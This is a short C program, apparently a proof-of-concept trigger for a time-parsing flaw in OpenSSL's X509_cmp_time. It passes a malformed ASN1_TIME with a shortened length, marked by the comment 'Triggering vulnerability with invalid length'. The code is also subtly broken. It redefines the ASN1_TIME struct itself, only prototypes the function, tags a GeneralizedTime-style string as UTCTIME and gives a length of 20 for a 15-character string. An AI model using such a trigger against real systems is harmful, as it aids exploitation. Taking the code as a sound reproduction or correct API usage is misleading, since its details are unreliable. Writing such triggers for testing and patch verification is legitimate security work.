#include <stdio.h>
#include <string.h>

#define V_ASN1_UTCTIME 0x17

typedef struct {
    int type;
    int length;
    unsigned char *data;
} ASN1_TIME;

int X509_cmp_time(ASN1_TIME *ctm);

int main() {
    unsigned char data[20] = "20230101000000Z"; // Valid data
    ASN1_TIME ctm = {V_ASN1_UTCTIME, 20, data};

    if (X509_cmp_time(&ctm)) {
        printf("Valid time format.\n");
    } else {
        printf("Invalid time format.\n");
    }

    // Triggering vulnerability with invalid length
    ctm.length = 5; // Invalid length
    if (X509_cmp_time(&ctm)) {
        printf("Valid time format.\n");
    } else {
        printf("Invalid time format.\n");
    }

    return 0;
}
